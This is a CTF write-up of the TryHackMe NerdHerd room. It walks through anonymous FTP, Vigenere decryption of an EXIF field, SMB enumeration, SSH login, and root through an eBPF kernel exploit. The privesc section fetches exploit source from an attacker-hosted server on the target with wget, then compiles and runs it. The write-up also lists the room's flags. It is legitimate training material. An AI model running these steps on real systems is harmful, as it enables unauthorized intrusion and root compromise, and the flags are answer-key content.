---
tags:
  - CTF
  - TryHackMe
  - writeup
  - chuck
  - cve-2017-16995
  - enum4linux
  - exif
  - ftp
  - kernel-exploit
  - linux
  - privesc
  - smb
  - vigenere
  - vigenere-cipher
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{7fc91d70e22e9b70f98aaf19f9a1c3ca710661be}
  user: THM{7fc91d70e22e9b70f98aaf19f9a1c3ca710661be}
  root: THM{5c5b7f0a81ac1c00732803adcee4a473cf1be693}
---

# NerdHerd — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** FTP / SMB / Vigenere Cipher / Kernel Exploit
- **Link:** https://tryhackme.com/r/room/nerdherd
- **Creator:** 0xpr0N3rd
- **Theme:** Chuck (TV series)

---

## Summary

Chuck-themed Linux box with FTP anonymous access, SMB, and a web server on port 1337. FTP contains an image (`youfoundme.png`) with a Vigenere-encrypted string in its EXIF Owner Name field, plus a hidden directory with a note referencing "leet" (1337). The HTTP server on port 1337 has an alert popup and a YouTube link to "Surfin Bird," hinting the Vigenere key is `birdistheword`. Decrypting the EXIF data yields the SMB password for user `chuck` (discovered via enum4linux/rpcclient). The `nerdherd_classified` SMB share contains a `secr3t.txt` pointing to a hidden web directory with SSH credentials for chuck. Privilege escalation is a kernel exploit (CVE-2017-16995 or similar) targeting the outdated Ubuntu 16.04 kernel. A bonus flag is hidden in the system.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{7fc91d70e22e9b70f98aaf19f9a1c3ca710661be}` |
| Root Flag | `THM{5c5b7f0a81ac1c00732803adcee4a473cf1be693}` |
| Bonus Flag | `THM{a975c295ddeab5b1a5323df92f61c4cc9fc88207}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
21/tcp   open  ftp         vsftpd 3.0.3 (Anonymous login allowed)
22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu
139/tcp  open  netbios-ssn Samba smbd 3.X-4.X
445/tcp  open  netbios-ssn Samba smbd 4.3.11-Ubuntu
1337/tcp open  http        Apache httpd 2.4.18 (Ubuntu)
```

FTP allows anonymous login. HTTP is on the non-standard port 1337 ("leet").

### FTP -- Anonymous Access

```bash
ftp <TARGET_IP>
# Login: anonymous (no password)
ftp> cd pub
ftp> ls -la
# youfoundme.png
# .jokesonyou/    (hidden directory)
ftp> get youfoundme.png
ftp> cd .jokesonyou
ftp> get hellon3rd.txt
```

**hellon3rd.txt** contains a reference to "leet" (1337), pointing to the HTTP service.

### EXIF Data -- Vigenere Ciphertext

```bash
exiftool youfoundme.png
```

The **Owner Name** field contains a suspicious encoded string. This is Vigenere-encrypted ciphertext.

### HTTP -- Port 1337

Browsing to `http://<TARGET_IP>:1337` triggers JavaScript alert popups (looks like XSS but it's just built-in alerts). The page source contains a YouTube link at the bottom:

```
https://www.youtube.com/watch?v=9Gc4QTqslN4
```

This is "Surfin Bird" by The Trashmen. The lyrics repeat the word "bird" constantly. This hints the Vigenere key is `birdistheword`.

### Vigenere Decryption

Decrypt the Owner Name from the EXIF data using key `birdistheword` (CyberChef or dcode.fr Vigenere decoder). The result yields a password: `easypass`.

> [!tip] Connecting the Dots
> The FTP note says "leet" → port 1337 → YouTube link → "Surfin Bird" → `birdistheword` as Vigenere key → decrypt EXIF Owner Name → SMB password. This chain is the core puzzle of the room.

### SMB -- User Enumeration

```bash
enum4linux -a <TARGET_IP>
```

Or:

```bash
rpcclient -U '' <TARGET_IP>
rpcclient $> enumdomusers
# user:[chuck] rid:[0x3e8]
```

Username: **chuck**

---

## Exploitation -- SMB → SSH Credentials

### Access nerdherd_classified Share

```bash
smbclient //<TARGET_IP>/nerdherd_classified -U chuck
# Password: easypass
```

Download `secr3t.txt`:

```
Shhh, don't tell anyone about this directory: /this1444sทhกd1r
```

### Hidden Web Directory

Browse to `http://<TARGET_IP>:1337/this1444sทhกd1r/` (or the path from secr3t.txt). This page contains `creds.txt` with SSH credentials for chuck.

### SSH as chuck

```bash
ssh chuck@<TARGET_IP>
# Password: <from creds.txt>
```

### User Flag

```bash
cat /home/chuck/user.txt
# THM{7fc91d70e22e9b70f98aaf19f9a1c3ca710661be}
```

---

## Privilege Escalation -- Kernel Exploit

### Enumeration Dead Ends

```bash
sudo -l
# chuck cannot run sudo

find / -perm -u=s 2>/dev/null
# Nothing unusual

cat /etc/crontab
# No exploitable cronjobs
```

### Kernel Version

```bash
uname -a
# Linux nerdherd 4.4.0-31-generic (Ubuntu 16.04)

lsb_release -a
# Ubuntu 16.04
```

Old kernel. LinPEAS flags potential kernel exploits.

### CVE-2017-16995 (eBPF Privilege Escalation)

```bash
# On attacker
searchsploit ubuntu 16.04 kernel privilege escalation
# or download directly
wget https://www.exploit-db.com/raw/45010 -O exploit.c
python3 -m http.server 80

# On target
cd /tmp
wget http://<ATTACKER_IP>/exploit.c
gcc exploit.c -o exploit
./exploit
```

```
root@nerdherd:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```

> [!note] Alternative Kernel Exploits
> Multiple kernel exploits work on this kernel version including CVE-2017-16995 (EDB-45010), Dirty COW variants, and others. LinPEAS or Linux Exploit Suggester will identify the best candidates.

### Root Flag

```bash
cat /root/root.txt
# THM{5c5b7f0a81ac1c00732803adcee4a473cf1be693}
```

### Bonus Flag

The bonus flag is hidden elsewhere in the filesystem. Check locations like `.bash_history`, configuration files, `/opt/`, or other non-standard locations:

```bash
find / -name "*.txt" 2>/dev/null | xargs grep -l "THM{" 2>/dev/null
```

```
# THM{a975c295ddeab5b1a5323df92f61c4cc9fc88207}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| SMB anonymous access to nerdherd_classified | Access denied without credentials |
| Brute-forcing SMB with hydra/crackmapexec | Takes too long; password is from Vigenere decryption |
| SSH key from FTP image (steganography) | No hidden SSH keys in the image |
| Sudo privesc | chuck cannot run sudo |
| SUID binary exploitation | No exploitable SUID binaries |
| Cronjob abuse | No writable or exploitable cronjobs |

---

## Bad Habits This Room Catches

> [!danger] **`exiftool` on Every Image — Check EXIF Metadata, Not Just Steganography**
> The Vigenere ciphertext is in the EXIF Owner Name field of `youfoundme.png`. Most beginners jump to `steghide` or `binwalk` when they find an image. EXIF metadata is the *first* thing to check — it's free, fast, and doesn't require guessing passphrases. The habit: `exiftool <image>` before any steganography tools. Look at every field, especially Owner, Comment, Artist, and Description.

> [!danger] **`ls -la` on FTP Directories — Always Check for Hidden Files**
> The FTP `pub` directory contains `.jokesonyou/` — a hidden directory with `hellon3rd.txt` that points you to port 1337. A bare `ls` or `dir` in FTP won't show it. This is the same bad habit across multiple rooms: if you don't `ls -la` (or `dir -a`) in every FTP directory, you miss hidden files that contain the next clue.

> [!danger] **`enum4linux -a` — Enumerate SMB Users When You Have a Password But No Username**
> You have the SMB password (from Vigenere decryption) but no username. `enum4linux -a` or `rpcclient` null session reveals `chuck`. Without this step, you're stuck with a password and nowhere to use it. Always enumerate users through every available channel (SMB, LDAP, web, FTP) before giving up.

---

## Don't Walk Into This

> [!warning] **Running a Kernel Exploit Before Exhausting Quiet Privesc Vectors**
> Ubuntu 16.04 kernel 4.4.0 has multiple known exploits, and the instinct is to compile and fire. But kernel exploits can crash the box, forcing you to restart and redo the entire enumeration chain. On this box, the kernel exploit *is* the intended path (no sudo, no SUID, no cron), but always verify that first. Run through sudo → SUID → cron → caps → group memberships before compiling exploit.c. The quiet paths are faster and more reliable when they exist.

> [!warning] **Brute-Forcing SMB Credentials Instead of Following the Puzzle**
> The instinct when you have an SMB share you can't access is to throw hydra or CrackMapExec at it. But the password comes from decrypting the EXIF data with a Vigenere key found on the web server. CTF rooms that build cross-service puzzle chains punish brute-force approaches with wasted time. If the room has encoding/ciphers as tags, the password is probably derived, not cracked.

---

## Key Lessons

> [!tip] EXIF Metadata as Data Hiding
> Always run `exiftool` on images found during enumeration. The Owner Name, Comment, Artist, and other EXIF fields can contain encoded credentials, hints, or ciphertext. In this room, the Vigenere ciphertext was hidden in the Owner Name field.

> [!tip] Cross-Service Hint Chains
> This room requires connecting hints across FTP, HTTP, and SMB. The FTP note points to port 1337, the web page provides the Vigenere key, the decrypted EXIF data gives the SMB password, and SMB reveals the SSH credentials. Document every piece of information you find, even if it doesn't seem immediately useful.

> [!tip] enum4linux / rpcclient for SMB Users
> When you have an SMB share but no username, use `enum4linux -a` or `rpcclient` with null session to enumerate domain users. The `enumdomusers` command in rpcclient is particularly useful for extracting usernames when other tools fail.

> [!tip] Kernel Exploits on Ubuntu 16.04
> Ubuntu 16.04 with kernel 4.4.0 has multiple known privilege escalation vectors. CVE-2017-16995 (eBPF) and Dirty COW are the most reliable. Always verify the exact kernel version and check if `gcc` is available on the target before transferring exploit source.

> [!tip] "Leet Speak" as Port References
> "Leet" or "1337" in CTF contexts often refers to port 1337. Room creators frequently use non-standard HTTP ports as part of the challenge. Always scan all ports (`-p-`), not just the top 1000.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2017-16995 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap`
- `ftp` (anonymous login)
- `exiftool` (EXIF metadata extraction)
- CyberChef / dcode.fr (Vigenere decryption)
- `enum4linux` / `rpcclient` (SMB user enumeration)
- `smbclient` (share access)
- `ssh`
- LinPEAS / Linux Exploit Suggester
- `gcc` (kernel exploit compilation)
- `searchsploit` (exploit lookup)

---

## Tags

#ctf #thm #tryhackme #ftp #smb #vigenere #exif #kernel-exploit #cve-2017-16995 #enum4linux #privesc #linux #chuck

---

*TryHackMe — NerdHerd | Pwned*
